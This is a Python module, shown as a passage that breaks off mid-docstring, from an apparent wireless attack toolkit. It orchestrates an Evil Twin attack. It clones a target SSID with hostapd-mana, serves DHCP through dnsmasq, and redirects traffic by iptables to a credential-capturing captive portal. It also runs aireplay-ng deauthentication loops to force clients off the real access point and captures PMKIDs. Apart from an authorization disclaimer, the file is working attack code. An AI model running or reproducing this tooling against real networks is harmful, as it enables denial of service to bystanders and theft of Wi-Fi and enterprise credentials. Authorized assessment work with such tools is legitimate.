"""Evil Twin state-machine orchestrator.

Use this only on networks you own or are explicitly authorized to assess. This
module drives external, battle-tested tools (hostapd/hostapd-mana, dnsmasq,
aireplay-ng, iptables, optional hcxdumptool) and never reimplements 802.11,
DHCP, or hostapd internals.

Every state transition is caused by a real tool event (log line, process exit,
portal POST) or a hard timeout. Cleanup always runs through ``finally``,
``atexit``, and SIGINT/SIGTERM handlers.
"""

from __future__ import annotations

import atexit
import contextlib
import ipaddress
import json
import logging
import os
import re
import signal
import socket
import sys
import tempfile
import threading
import time
from collections.abc import Callable
from dataclasses import asdict
from datetime import UTC, datetime
from pathlib import Path
from types import FrameType
from typing import Any

from ..capture.interfaces import list_interfaces
from ..capture.network import interface_wireless_info
from ..capture.wifi_toolkit import prepare_network_manager, restore_network_manager
from ..config.models import AppConfig, EvilTwinConfig, EvilTwinStrategy, WpaMode
from ..errors import EvilTwinError
from ..storage.evil_twin import EvilTwinStore
from .configs import (
    interface_mode,
    iptables_delete_args,
    iptables_list_args,
    iptables_rule_args,
    parse_iw_dev_phys,
    parse_iw_supported_modes,
    parse_mana_credentials,
    render_dnsmasq,
    render_hostapd,
)
from .models import (
    Credential,
    EvilTwinOptions,
    EvilTwinResult,
    TargetAP,
    TransitionRecord,
)
from .pmkid import capture_pmkid
from .portal import PortalServer
from .process import (
    LogTailer,
    ToolProcess,
    find_tool,
    open_log_window,
    run_tool,
    spawn_tool,
    tail_log,
)
from .state import (
    EvilTwinEvent,
    EvilTwinState,
    InvalidTransition,
    StateMachine,
    StateTimeout,
    StopRequested,
)

logger = logging.getLogger(__name__)

_BSSID_RE = re.compile(r"^(?:[0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$")
_SESSION_STATE_FILE = "active_session.json"


def _pid_alive(pid: int) -> bool:
    """Return True when ``pid`` names a live process we can see."""

    if pid <= 0:
        return False
    try:
        os.kill(pid, 0)
    except ProcessLookupError:
        return False
    except PermissionError:
        return True
    except OSError:
        return False
    return True


def _secure_path(path: Path, mode: int) -> None:
    """Best-effort tighten permissions on a session artifact."""

    with contextlib.suppress(OSError):
        path.chmod(mode)


def _wireless_interfaces() -> list[tuple[str, bool]]:
    """Return ``(name, is_monitor)`` for every wireless interface on the host."""

    discovered: list[tuple[str, bool]] = []
    try:
        infos = list_interfaces(include_virtual=True)
    except OSError:  # pragma: no cover - unusual host
        return discovered
    for info in infos:
        try:
            wireless = interface_wireless_info(info.name)
        except OSError:  # pragma: no cover - interface disappeared mid-scan
            continue
        if wireless["wireless"]:
            discovered.append((info.name, bool(wireless["monitor_mode"])))
    return discovered


def autodetect_interfaces(monitor: str, ap: str) -> tuple[str, str]:
    """Fill in missing adapter names from the host's wireless interfaces.

    Prefer an interface already in monitor mode for the recon/deauth role and a
    managed interface for the rogue AP. If the host has no monitor-mode
    interface yet, the first wireless interface is used as the monitor radio so
    preflight can tell the operator exactly how to enable monitor mode.
    """

    candidates = _wireless_interfaces()
    if not monitor:
        monitor = next((name for name, is_monitor in candidates if is_monitor), "")
    if not monitor and candidates:
        monitor = candidates[0][0]
    if not ap:
        ap = next(
            (
                name
                for name, is_monitor in candidates
                if name != monitor and not is_monitor
            ),
            "",
        )
    if not ap:
        ap = next((name for name, _ in candidates if name != monitor), "")
    return monitor, ap


def _is_wireless(interface: str) -> bool:
    """Return whether ``interface`` exists and is a wireless adapter."""

    if not interface:
        return False
    try:
        return bool(interface_wireless_info(interface)["wireless"])
    except OSError:  # pragma: no cover - interface disappeared mid-scan
        return False


def resolve_interfaces(
    monitor: str,
    ap: str,
    *,
    preferred: str = "",
) -> tuple[str, str]:
    """Fill missing Evil Twin roles, honouring the operator's saved adapter.

    ``preferred`` is the adapter selected for capture (``capture.interface``).
    It takes precedence over host enumeration so a USB adapter is not silently
    replaced by the built-in radio. It is only used for the AP role when it is
    not already serving as the monitor radio.
    """

    monitor = monitor.strip()
    ap = ap.strip()
    preferred = preferred.strip()
    if not monitor and _is_wireless(preferred):
        monitor = preferred
    if not ap and preferred and preferred != monitor and _is_wireless(preferred):
        ap = preferred
    if not monitor or not ap:
        detected_monitor, detected_ap = autodetect_interfaces(monitor, ap)
        monitor = monitor or detected_monitor
        ap = ap or detected_ap
    return monitor, ap



class IptablesManager:
    """Add and remove exactly the redirect rule owned by this session."""

    def __init__(
        self,
        config: EvilTwinConfig,
        *,
        session_tag: str = "",
        logger: logging.Logger | None = None,
    ) -> None:
        self.config = config
        self.session_tag = session_tag
        self.logger = logger or logging.getLogger(__name__)
        self.installed = False
        self._installed_interface = ""
        self._installed_ip = ""
        self._installed_port = 0

    def _args(
        self,
        action: str,
        *,
        ap_interface: str,
        portal_ip: str,
        portal_port: int,
    ) -> list[str]:
        return iptables_rule_args(
            action,
            ap_interface=ap_interface,
            portal_ip=portal_ip,
            portal_port=portal_port,
            binary=self.config.iptables_binary,
            comment=self.session_tag or None,
        )

    def install(self, *, ap_interface: str, portal_ip: str, portal_port: int) -> None:
        check = run_tool(
            self._args(
                "-C",
                ap_interface=ap_interface,
                portal_ip=portal_ip,
                portal_port=portal_port,
            ),
            timeout=15,
            sudo=True,
        )
        if check.returncode != 0:
            run_tool(
                self._args(
                    "-A",
                    ap_interface=ap_interface,
                    portal_ip=portal_ip,
                    portal_port=portal_port,
                ),
                timeout=15,
                sudo=True,
                check=True,
            )
        self.installed = True
        self._installed_interface = ap_interface
        self._installed_ip = portal_ip
        self._installed_port = portal_port
        self.logger.info(
            "installed HTTP redirect on %s -> %s:%s", ap_interface, portal_ip, portal_port
        )

    def remove(self) -> None:
        if not self.installed:
            return
        result = run_tool(
            self._args(
                "-D",
                ap_interface=self._installed_interface or self.config.ap_interface,
                portal_ip=self._installed_ip or self.config.portal.ip,
                portal_port=self._installed_port or self.config.portal.port,
            ),
            timeout=15,
            sudo=True,
        )
        if result.returncode != 0:
            self.logger.warning("could not remove the iptables redirect rule")
        self.installed = False
        self.logger.info("removed HTTP redirect rule")

    @classmethod
    def remove_by_tag(
        cls,
        tag: str,
        *,
        binary: str = "iptables",
        logger: logging.Logger | None = None,
    ) -> bool:
        """Remove every NAT rule carrying ``tag`` (used for stale sessions)."""

        log = logger or logging.getLogger(__name__)
        if not tag:
            return False
        listing = run_tool(iptables_list_args(binary=binary), timeout=15, sudo=True)
        if listing.returncode != 0:
            return False
        removed = False
        for line in (listing.stdout or "").splitlines():
            if tag not in line:
                continue
            args = iptables_delete_args(line, binary=binary)
            if args is None:
                continue
            result = run_tool(args, timeout=15, sudo=True)
            if result.returncode == 0:
                removed = True
                log.info("removed stale iptables rule tagged %s", tag)
        return removed


class DeauthLoop:
    """Run aireplay-ng in a stoppable thread."""

    def __init__(
        self,
        config: EvilTwinConfig,
        *,
        interface: str,
        bssid: str,
        session_dir: Path,
        show_viewer: bool,
        logger: logging.Logger,
        on_failure: Callable[[str], None] | None = None,
    ) -> None:
        self.config = config
        self.interface = interface
        self.bssid = bssid
        self.session_dir = session_dir
        self.show_viewer = show_viewer
        self.logger = logger
        self.on_failure = on_failure
        self._stop = threading.Event()
        self._thread: threading.Thread | None = None
        self._viewer: ToolProcess | None = None

    def start(self) -> None:
        if self._thread is not None:
            return
        self._thread = threading.Thread(target=self._run, name="evil-twin-deauth", daemon=True)
        self._thread.start()

    def _command(self) -> list[str]:
        binary = find_tool(self.config.aireplay_binary) or self.config.aireplay_binary
        command = [binary, "--deauth", str(self.config.deauth.count), "-a", self.bssid]
        if self.config.deauth.target_client:
            command.extend(["-c", self.config.deauth.target_client])
        command.append(self.interface)
        return command

    def _run(self) -> None:
        log_path = self.session_dir / "deauth.log"
        log_path.parent.mkdir(parents=True, exist_ok=True)
        log_path.touch(exist_ok=True)
        if self.show_viewer:
            self._viewer = open_log_window("netaresenal - aireplay-ng deauth", log_path)
        try:
            while not self._stop.is_set():
                process = spawn_tool(self._command(), log_path=log_path, sudo=True)
                try:
                    while not self._stop.is_set() and process.is_alive():
                        process.wait(timeout=0.2)
                finally:
                    process.stop()
                code = process.process.returncode
                if not self._stop.is_set() and code not in (0, None):
                    detail = f"aireplay-ng exited with status {code}"
                    recent = tail_log(log_path, lines=10)
                    if recent:
                        detail += f": {recent}"
                    self.logger.error("deauth loop failed: %s", detail)
                    if self.on_failure is not None:
                        self.on_failure(detail)
                    return
                # count=0 means "deauth forever"; the process is killed above.
                if self.config.deauth.count == 0:
                    break
                self._stop.wait(self.config.deauth.interval_seconds)
        except EvilTwinError as exc:
            self.logger.error("deauth loop failed: %s", exc)
            if self.on_failure is not None:
                self.on_failure(str(exc))
        finally:
            if self._viewer is not None:
                self._viewer.stop()

    def stop(self) -> None:
        self._stop.set()
        thread = self._thread
        if thread is not None and thread.is_alive():
            thread.join(timeout=5.0)
        self._thread = None


class EvilTwinOrchestrator:
    """Drive one Evil Twin session through explicit states."""

    def __init__(
        self,
        config: AppConfig,
        *,
        options: EvilTwinOptions | None = None,
        store: EvilTwinStore | None = None,
        logger: logging.Logger | None = None,
    ) -> None:
        self.app_config = config
        self.config = config.evil_twin
        self.options = options or EvilTwinOptions()
        self.store = store
        self.logger = logger or logging.getLogger(__name__)
        self.machine = StateMachine()

        self._effective: EvilTwinConfig | None = None
        self._stop = threading.Event()
        self._started = False
        self._cleanup_done = False
        self._session_dir: Path | None = None
        self._tempdir: tempfile.TemporaryDirectory[str] | None = None
        self._old_handlers: dict[int, Any] = {}
        self._processes: list[ToolProcess] = []
        self._viewers: list[ToolProcess] = []
        self._tailers: list[LogTailer] = []
        self._portal: PortalServer | None = None
        self._deauth: DeauthLoop | None = None
        self._iptables: IptablesManager | None = None
        self._ap_ip_added = False
        self._nm_previous: str | None = None
        self._dhcp_seen = False
        self._client_seen = False
        self._portal_hit = False
        self._redirect_installed = False
        self._session_tag = ""
        self._active_state_path: Path | None = None
        self._watchers: list[threading.Thread] = []
        self._pmkid_path: Path | None = None
        self._credout_path: Path | None = None
        self._captured: list[Credential] = []

    # -- configuration -----------------------------------------------------
    def _effective_config(self) -> EvilTwinConfig:
        updates: dict[str, Any] = {}
        if self.options.monitor_interface:
            updates["monitor_interface"] = self.options.monitor_interface
        if self.options.ap_interface:
            updates["ap_interface"] = self.options.ap_interface
        if self.options.strategy is not None:
            updates["strategy"] = self.options.strategy
        if self.options.log_credentials is not None:
            updates["log_credentials"] = self.options.log_credentials
        if self.options.open_xterm is not None:
            updates["open_xterm"] = self.options.open_xterm

        target_updates: dict[str, Any] = {}
        if self.options.bssid:
            target_updates["bssid"] = self.options.bssid.strip().lower()
        if self.options.ssid:
            target_updates["ssid"] = self.options.ssid.strip()
        if self.options.channel is not None:
            target_updates["channel"] = self.options.channel
        if target_updates:
            updates["target"] = self.config.target.model_copy(update=target_updates)

        monitor = (updates.get("monitor_interface") or self.config.monitor_interface).strip()
        ap = (updates.get("ap_interface") or self.config.ap_interface).strip()
        if not monitor or not ap:
            detected_monitor, detected_ap = resolve_interfaces(
                monitor,
                ap,
                preferred=self.app_config.capture.interface,
            )
            if not monitor and detected_monitor:
                updates["monitor_interface"] = detected_monitor
            if not ap and detected_ap:
                updates["ap_interface"] = detected_ap

        effective = self.config.model_copy(update=updates)
        target = self._target(effective)
        if target.ssid and effective.portal.server_name in {"", "Free Wi-Fi"}:
            updates["portal"] = effective.portal.model_copy(
                update={"server_name": target.ssid}
            )
        return self.config.model_copy(update=updates)

    def _target(self, config: EvilTwinConfig) -> TargetAP:
        return TargetAP(
            bssid=config.target.bssid.strip().lower(),
            ssid=config.target.ssid.strip() or config.hostapd.ssid,
            channel=config.target.channel or config.hostapd.channel,
        )

    # -- validation / dry run ---------------------------------------------
    def _iw_mode(self, interface: str, config: EvilTwinConfig) -> str | None:
        binary = find_tool(config.iw_binary) or config.iw_binary
        try:
            result = run_tool([binary, "dev", interface, "info"], timeout=10)
        except EvilTwinError:
            self.logger.debug("iw is unavailable while reading %s", interface, exc_info=True)
            return None
        if result.returncode != 0:
            return None
        return interface_mode((result.stdout or "") + (result.stderr or ""))

    def _iw_list(self, config: EvilTwinConfig) -> str | None:
        binary = find_tool(config.iw_binary) or config.iw_binary
        try:
            result = run_tool([binary, "list"], timeout=15)
        except EvilTwinError:
            self.logger.debug("iw list failed", exc_info=True)
            return None
        if result.returncode != 0:
            return None
        return (result.stdout or "") + (result.stderr or "")

    def _radio_issues(self, config: EvilTwinConfig) -> list[str]:
        """Hardware capabilities that only ``iw`` can report."""

        issues: list[str] = []
        monitor = config.monitor_interface.strip()
        ap = config.ap_interface.strip()
        listing = self._iw_list(config)
        if listing is not None:
            modes = parse_iw_supported_modes(listing)
            if modes and "ap" not in modes:
                issues.append(
                    "the wireless hardware does not advertise AP mode in `iw list`"
                )
            if modes and "monitor" not in modes:
                issues.append(
                    "the wireless hardware does not advertise monitor mode in `iw list`"
                )
        binary = find_tool(config.iw_binary) or config.iw_binary
        try:
            devices = run_tool([binary, "dev"], timeout=10)
        except EvilTwinError:
            devices = None
        if devices is not None and devices.returncode == 0:
            phys = parse_iw_dev_phys((devices.stdout or "") + (devices.stderr or ""))
            monitor_phy = phys.get(monitor)
            ap_phy = phys.get(ap)
            if monitor_phy is not None and ap_phy is not None and monitor_phy == ap_phy:
                issues.append(
                    f"monitor and AP interfaces share phy#{monitor_phy}; "
                    "one radio cannot do monitor and AP at the same time — "
                    "use two physical adapters"
                )
        return issues

    def _interface_issues(
        self, config: EvilTwinConfig, *, probe: bool = True
    ) -> list[str]:
        issues: list[str] = []
        monitor = config.monitor_interface.strip()
        ap = config.ap_interface.strip()
        if not monitor:
            issues.append("evil_twin.monitor_interface is required")
        if not ap:
            issues.append("evil_twin.ap_interface is required")
        if monitor and ap and monitor == ap:
            issues.append("monitor_interface and ap_interface must be different adapters")

        try:
            present = {name for _, name in socket.if_nameindex()}
        except OSError:  # pragma: no cover - unusual host
            present = set()
        for label, interface in (("monitor", monitor), ("ap", ap)):
            if interface and present and interface not in present:
                issues.append(f"{label} interface {interface!r} does not exist")

        if not probe:
            return issues

        monitor_present = bool(monitor) and (not present or monitor in present)
        if monitor_present:
            mode = self._iw_mode(monitor, config)
            if mode is None:
                issues.append(f"could not read the mode of monitor interface {monitor!r}")
            elif mode != "monitor":
                issues.append(
                    f"monitor interface {monitor!r} is in {mode!r} mode; run "
                    f"`iw dev {monitor} set type monitor` and bring it up"
                )
        ap_present = bool(ap) and (not present or ap in present)
        if ap_present and ap != monitor:
            mode = self._iw_mode(ap, config)
            if mode is None:
                issues.append(f"could not read the mode of AP interface {ap!r}")
            elif mode == "monitor":
                issues.append(
                    f"AP interface {ap!r} is in monitor mode; use a second managed adapter"
                )
            elif mode not in {"managed", "ap", "__ap"}:
                issues.append(
                    f"AP interface {ap!r} is in {mode!r} mode; expected managed or AP"
                )
        if monitor_present or ap_present:
            issues.extend(self._radio_issues(config))
        return issues

    def _tool_issues(self, config: EvilTwinConfig) -> list[str]:
        issues: list[str] = []
        required = [
            config.hostapd_binary(),
            config.dnsmasq_binary,
            config.iptables_binary,
            config.iw_binary,
            config.ip_binary,
            config.aireplay_binary,
        ]
        for name in required:
            if find_tool(name) is None:
                issues.append(f"required tool not found: {name}")

        if (
            config.strategy is not EvilTwinStrategy.EVIL_TWIN_ONLY
            and find_tool(config.hcxdumptool.binary) is None
        ):
            message = f"optional tool not found: {config.hcxdumptool.binary}"
            if config.strategy is EvilTwinStrategy.PMKID_FIRST:
                issues.append(message)
            else:
                self.logger.warning("%s; continuing with Evil Twin only", message)
        return issues

    def _target_issues(self, config: EvilTwinConfig) -> list[str]:
        issues: list[str] = []
        target = self._target(config)
        if target.bssid and not _BSSID_RE.match(target.bssid):
            issues.append(f"invalid target BSSID: {target.bssid!r}")
        if not target.ssid:
            issues.append("evil_twin.target.ssid or hostapd.ssid is required")
        if not 1 <= target.channel <= 196:
            issues.append(f"invalid target channel: {target.channel}")
        try:
            portal = ipaddress.ip_address(config.portal.ip)
        except ValueError:
            issues.append(f"invalid portal IP: {config.portal.ip!r}")
        else:
            if portal.version != 4:
                issues.append("portal IP must be IPv4")
        dhcp_values: dict[str, ipaddress.IPv4Address] = {}
        for label, value in (
            ("dhcp_start", config.portal.dhcp_start),
            ("dhcp_end", config.portal.dhcp_end),
        ):
            try:
                address = ipaddress.ip_address(value)
            except ValueError:
                issues.append(f"invalid {label}: {value!r}")
                continue
            if address.version != 4:
                issues.append(f"{label} must be IPv4")
                continue
            dhcp_values[label] = address
        if len(dhcp_values) == 2:
            if int(dhcp_values["dhcp_start"]) > int(dhcp_values["dhcp_end"]):
                issues.append("portal.dhcp_start must not be greater than portal.dhcp_end")
            try:
                network = ipaddress.ip_network(
                    f"{config.portal.ip}/{config.portal.netmask}", strict=False
                )
            except ValueError:
                pass
            else:
                for label, address in dhcp_values.items():
                    if address not in network:
                        issues.append(f"portal.{label} is outside {network}")
        if config.hostapd.wpa_mode is WpaMode.PERSONAL and not (
            8 <= len(config.hostapd.wpa_passphrase) <= 63
        ):
            issues.append("hostapd.wpa_passphrase must be 8-63 characters")
        if len(config.hostapd.country_code) != 2:
            issues.append("hostapd.country_code must be a two-letter regulatory code")
        if config.portal.port > 1024 and config.portal.port != 80:
            self.logger.debug(
                "portal port %s is non-standard; clients may not follow the redirect",
                config.portal.port,
            )
        return issues

    def _privilege_issues(self, *, probe: bool = True) -> list[str]:
        if sys.platform != "linux":
            return ["Evil Twin orchestration is supported on Linux only"]
        if os.geteuid() == 0:
            return []
        if not probe:
            return []
        if sys.stdin.isatty():
            return []
        try:
            result = run_tool(["sudo", "-n", "true"], timeout=5)
        except EvilTwinError:
            return ["run as root or grant passwordless sudo for the tool wrappers"]
        if result.returncode != 0:
            return ["run as root or grant passwordless sudo for the tool wrappers"]
        return []

    def validate(self, *, probe: bool = False) -> list[str]:
        """Return preflight problems.

        ``probe=False`` performs only offline checks (config, interface
        existence, and tool lookups). ``probe=True`` additionally runs ``iw``
        and ``sudo -n`` to verify adapter modes, radio capabilities, and
        privileges. ``run()`` always probes; ``dry_run()`` only probes when the
        operator asks for it.
        """

        config = self._effective_config()
        issues: list[str] = []
        issues.extend(self._interface_issues(config, probe=probe))
        issues.extend(self._tool_issues(config))
        issues.extend(self._target_issues(config))
        issues.extend(self._privilege_issues(probe=probe))
        return issues

    def dry_run(self, *, probe: bool = False) -> EvilTwinResult:
        """Validate offline by default; ``probe=True`` also checks hardware."""

        issues = self.validate(probe=probe)
        if issues:
            return EvilTwinResult(
                state=EvilTwinState.IDLE,
                message="dry run found blocking issues",
                issues=tuple(issues),
            )
        suffix = "" if probe else " (offline checks only)"
        return EvilTwinResult(
            state=EvilTwinState.IDLE,
            message=f"dry run passed; no tool was spawned{suffix}",
        )

    # -- public run --------------------------------------------------------
    def run(self) -> EvilTwinResult:
        """Run a full session, always cleaning up before returning or raising."""

        issues = self.validate(probe=True)
        if issues:
            raise EvilTwinError("Evil Twin preflight failed: " + "; ".join(issues))

        self._effective = self._effective_config()
        self._cleanup_stale_session(self._effective)
        self._session_dir = self._create_session_dir(self._effective)
        self._session_tag = f"netaresenal-{self._session_dir.name}-{os.getpid()}"
        self._tempdir = tempfile.TemporaryDirectory(prefix="netaresenal-evil-twin-")
        self._iptables = IptablesManager(
            self._effective,
            session_tag=self._session_tag,
            logger=self.logger,
        )
        self._write_active_session(self._effective)
        self._started = True
        self._record(
            "session_start",
            {
                "monitor_interface": self._effective.monitor_interface,
                "ap_interface": self._effective.ap_interface,
                "target": asdict(self._target(self._effective)),
                "strategy": self._effective.strategy.value,
            },
        )
        self._install_signals()
        atexit.register(self.cleanup)

        stopped = False
        try:
            self._emit(EvilTwinEvent.START, detail="session starting")
            self._run_session(self._effective)
        except StopRequested as exc:
            stopped = True
            self._safe_emit(EvilTwinEvent.STOP_REQUESTED, detail=str(exc))
        except (StateTimeout, EvilTwinError, OSError) as exc:
            self.logger.error("Evil Twin failed: %s", exc)
            self._safe_emit(EvilTwinEvent.FAILED, detail=str(exc))
            raise
        except Exception as exc:
            # Cleanup must still run for programming or platform failures.
            self.logger.exception("Evil Twin failed unexpectedly")
            self._safe_emit(EvilTwinEvent.FAILED, detail=str(exc))
            raise
        finally:
            self.cleanup()
            self._restore_signals()
            with contextlib.suppress(Exception):
                atexit.unregister(self.cleanup)

        message = "stopped by operator" if stopped else "session complete"
        return self._result(self.machine.state, message)

    def _run_session(self, config: EvilTwinConfig) -> None:
        assert self._session_dir is not None
        target = self._target(config)
        self._warn_if_not_allowlisted(config, target)
        self._record("target", {"bssid": target.bssid, "ssid": target.ssid, "channel": target.channel})
        self.logger.info(
            "Evil Twin target %s (%s) channel %s; strategy=%s",
            target.ssid,
            target.bssid,
            target.channel,
            config.strategy.value,
        )

        self._prepare_monitor_interface(config, target)

        if config.strategy is not EvilTwinStrategy.EVIL_TWIN_ONLY:
            pmkid = capture_pmkid(
                config,
                monitor_interface=config.monitor_interface,
                session_dir=self._session_dir,
                target_bssid=target.bssid,
                logger=self.logger,
                show_viewer=self._show_xterm(config),
                stop_event=self._stop,
            )
            self._record(
                "pmkid",
                {"captured": pmkid.captured, "attempted": pmkid.attempted, "message": pmkid.message},
            )
            if pmkid.captured:
                self._pmkid_path = pmkid.path
                if config.strategy is EvilTwinStrategy.PMKID_FIRST:
                    self._safe_emit(
                        EvilTwinEvent.PMKID_CAPTURED,
                        detail="PMKID captured; pmkid_first strategy complete",
                    )
                    self._safe_emit(
                        EvilTwinEvent.STOP_REQUESTED,
                        detail="PMKID captured with pmkid_first strategy",
                    )
                    return

        self._release_ap_network_manager(config)
        self._bring_ap_interface_up(config)
        self._start_hostapd(config, target)
        self.machine.wait_for(
            EvilTwinEvent.AP_ENABLED,
            timeout=config.timeouts.ap_up_seconds,
            stop_event=self._stop,
        )
        mode = self._iw_mode(config.ap_interface, config)
        if mode not in {"ap", "__ap"}:
            raise EvilTwinError(
                f"{config.ap_interface} did not enter AP mode (iw reports {mode!r})"
            )
        # Assign the portal address only after hostapd owns the interface; doing
        # it earlier lets hostapd (or NetworkManager) flush it, which makes the
        # portal bind fail with EADDRNOTAVAIL ("Cannot assign requested address").
        self._configure_ap_interface(config)
        if self.machine.state is EvilTwinState.RECON:
            self._emit(EvilTwinEvent.AP_ENABLED, detail=f"iw mode={mode}")
        else:
            self.logger.info("%s verified in AP mode", config.ap_interface)

        self._start_dnsmasq(config)
        self._ensure_ap_address(config)
        self._start_portal(config)
        assert self._iptables is not None
        self._iptables.install(
            ap_interface=config.ap_interface,
            portal_ip=config.portal.ip,
            portal_port=config.portal.port,
        )
        self._redirect_installed = True
        self._safe_emit(EvilTwinEvent.REDIRECT_INSTALLED)
        self._maybe_portal_ready()

        self._safe_emit(EvilTwinEvent.START_DEAUTH)
        if target.bssid:
            self._deauth = DeauthLoop(
                config,
                interface=config.monitor_interface,
                bssid=target.bssid,
                session_dir=self._session_dir,
                show_viewer=self._show_xterm(config),
                logger=self.logger,
                on_failure=lambda detail: self._safe_emit(
                    EvilTwinEvent.PROCESS_EXITED, detail=detail
                ),
            )
            self._deauth.start()
        else:
            self.logger.warning(
                "no target BSSID; skipping deauth and waiting for clients to join "
                "the rogue AP on their own"
            )
        try:
            if self._client_seen:
                self._safe_emit(
                    EvilTwinEvent.CLIENT_CONNECTED,
                    detail="client connected before the deauth loop started",
                )
            self.machine.wait_for(
                EvilTwinEvent.CLIENT_CONNECTED,
                timeout=config.timeouts.client_assoc_seconds,
                stop_event=self._stop,
            )
        finally:
            if self._deauth is not None:
                self._deauth.stop()

        self._maybe_portal_ready()
        self.machine.wait_for(
            EvilTwinEvent.PORTAL_READY,
            timeout=config.timeouts.portal_active_seconds,
            stop_event=self._stop,
        )

        self._wait_for_credentials(config)
        if config.stop_after_capture:
            self._safe_emit(EvilTwinEvent.STOP_REQUESTED, detail="credential captured")
        else:
            self._wait_for_more_credentials(config)

    # -- tool lifecycle ----------------------------------------------------
    def _prepare_monitor_interface(self, config: EvilTwinConfig, target: TargetAP) -> None:
        """Lock the monitor radio to the target channel before deauth work."""

        iw_binary = find_tool(config.iw_binary) or config.iw_binary
        run_tool(
            [iw_binary, "dev", config.monitor_interface, "set", "channel", str(target.channel)],
            timeout=15,
            sudo=True,
            check=True,
        )
        self.logger.info(
            "monitor interface %s locked to channel %s",
            config.monitor_interface,
            target.channel,
        )

    def _release_ap_network_manager(self, config: EvilTwinConfig) -> None:
        """Keep NetworkManager from flushing the AP address while hostapd runs."""

        ok, message, previous = prepare_network_manager(config.ap_interface)
        if ok:
            self._nm_previous = previous
            self.logger.info("%s: %s", config.ap_interface, message)
        else:
            self.logger.warning("%s; continuing without releasing it", message)

    def _bring_ap_interface_up(self, config: EvilTwinConfig) -> None:
        """Bring the AP adapter up before hostapd starts."""

        ip_binary = find_tool(config.ip_binary) or config.ip_binary
        run_tool(
            [ip_binary, "link", "set", config.ap_interface, "up"],
            timeout=15,
            sudo=True,
            check=True,
        )

    def _ensure_ap_address(self, config: EvilTwinConfig) -> None:
        """Re-assert the portal address right before the portal binds."""

        ip_binary = find_tool(config.ip_binary) or config.ip_binary
        address = f"{config.portal.ip}/{config.portal.netmask}"
        run_tool(
            [ip_binary, "addr", "replace", address, "dev", config.ap_interface],
            timeout=15,
            sudo=True,
            check=True,
        )
        self._ap_ip_added = True

    def _configure_ap_interface(self, config: EvilTwinConfig) -> None:
        ip_binary = find_tool(config.ip_binary) or config.ip_binary
        address = f"{config.portal.ip}/{config.portal.netmask}"
        run_tool(
            [ip_binary, "link", "set", config.ap_interface, "up"],
            timeout=15,
            sudo=True,
            check=True,
        )
        run_tool(
            [ip_binary, "addr", "replace", address, "dev", config.ap_interface],
            timeout=15,
            sudo=True,
            check=True,
        )
        self._ap_ip_added = True
        self.logger.info("configured %s with %s", config.ap_interface, address)

    def _start_hostapd(self, config: EvilTwinConfig, target: TargetAP) -> None:
        assert self._tempdir is not None
        assert self._session_dir is not None
        temp = Path(self._tempdir.name)
        config_path = temp / "hostapd.conf"
        credout: Path | None = None
        if config.hostapd.wpa_mode is WpaMode.ENTERPRISE:
            if config.hostapd.mana_credout:
                credout = Path(config.hostapd.mana_credout).expanduser()
                if not credout.is_absolute():
                    credout = self._session_dir / credout
            else:
                credout = self._session_dir / "hostapd-credentials.log"
            credout.parent.mkdir(parents=True, exist_ok=True)
            self._credout_path = credout
        config_path.write_text(
            render_hostapd(
                config,
                interface=config.ap_interface,
                ssid=target.ssid,
                channel=target.channel,
                credout=credout,
            ),
            encoding="utf-8",
        )
        _secure_path(config_path, 0o600)
        log_path = self._session_dir / "hostapd.log"
        binary = find_tool(config.hostapd_binary()) or config.hostapd_binary()
        process = spawn_tool([binary, str(config_path)], log_path=log_path, sudo=True)
        self._processes.append(process)
        self._add_viewer("netaresenal - hostapd", log_path, config)
        self._tail(log_path, self._on_hostapd_line)
        self._watch_process(process, "hostapd")
        self.logger.info("hostapd started from %s", config_path)

    def _start_dnsmasq(self, config: EvilTwinConfig) -> None:
        assert self._tempdir is not None
        assert self._session_dir is not None
        temp = Path(self._tempdir.name)
        config_path = temp / "dnsmasq.conf"
        config_path.write_text(
            render_dnsmasq(config, interface=config.ap_interface),
            encoding="utf-8",
        )
        _secure_path(config_path, 0o600)
        log_path = self._session_dir / "dnsmasq.log"
        binary = find_tool(config.dnsmasq_binary) or config.dnsmasq_binary
        process = spawn_tool(
            [binary, "--no-daemon", "--log-facility=-", f"--conf-file={config_path}"],
            log_path=log_path,
            sudo=True,
        )
        self._processes.append(process)
        self._add_viewer("netaresenal - dnsmasq", log_path, config)
        self._tail(log_path, self._on_dnsmasq_line)
        self._watch_process(process, "dnsmasq")
        self.logger.info("dnsmasq started from %s", config_path)

    def _start_portal(self, config: EvilTwinConfig) -> None:
        portal = PortalServer(
            config,
            logger=self.logger,
            on_first_hit=self._on_portal_hit,
        )
        portal.start()
        self._portal = portal

    def _add_viewer(
        self, title: str, log_path: Path, config: EvilTwinConfig
    ) -> None:
        if not self._show_xterm(config):
            return
        viewer = open_log_window(title, log_path)
        if viewer is not None:
            self._viewers.append(viewer)

    def _show_xterm(self, config: EvilTwinConfig) -> bool:
        if self.options.open_xterm is not None:
            return self.options.open_xterm
        return config.open_xterm

    def _tail(self, path: Path, callback: Any) -> None:
        tailer = LogTailer(path, callback)
        tailer.start()
        self._tailers.append(tailer)

    def _watch_process(self, process: ToolProcess, label: str) -> None:
        """Turn an unexpected tool exit into a PROCESS_EXITED event."""

        def watch() -> None:
            while not self._stop.is_set():
                if not process.is_alive():
                    code = process.process.returncode
                    if not self._cleanup_done:
                        detail = f"{label} exited unexpectedly with status {code}"
                        recent = tail_log(process.log_path, lines=10)
                        if recent:
                            detail += f": {recent}"
                        self._safe_emit(
                            EvilTwinEvent.PROCESS_EXITED,
                            detail=detail,
                        )
                    return
                process.wait(timeout=0.2)

        thread = threading.Thread(
            target=watch,
            name=f"evil-twin-watch-{label}",
            daemon=True,
        )
        thread.start()
        self._watchers.append(thread)

    # -- event handlers ----------------------------------------------------
    def _on_hostapd_line(self, line: str) -> None:
        lowered = line.lower()
        self.logger.debug("hostapd: %s", line)
        if "ap-enabled" in lowered or "setup of interface done" in lowered:
            self._safe_emit(EvilTwinEvent.AP_ENABLED, detail=line)
        elif "ap-sta-connected" in lowered:
            self._client_seen = True
            self._safe_emit(EvilTwinEvent.CLIENT_CONNECTED, detail=line)

    def _on_dnsmasq_line(self, line: str) -> None:
        lowered = line.lower()
        self.logger.debug("dnsmasq: %s", line)
        if "dhcpack" in lowered:
            self._dhcp_seen = True
            self._safe_emit(EvilTwinEvent.DHCP_LEASED, detail=line)
            self._maybe_portal_ready()

    def _on_portal_hit(self) -> None:
        self.logger.info("captive portal received its first client request")
        self._portal_hit = True
        self._maybe_portal_ready()

    def _maybe_portal_ready(self) -> None:
        """Advance to PORTAL_ACTIVE once a client is present and redirected.

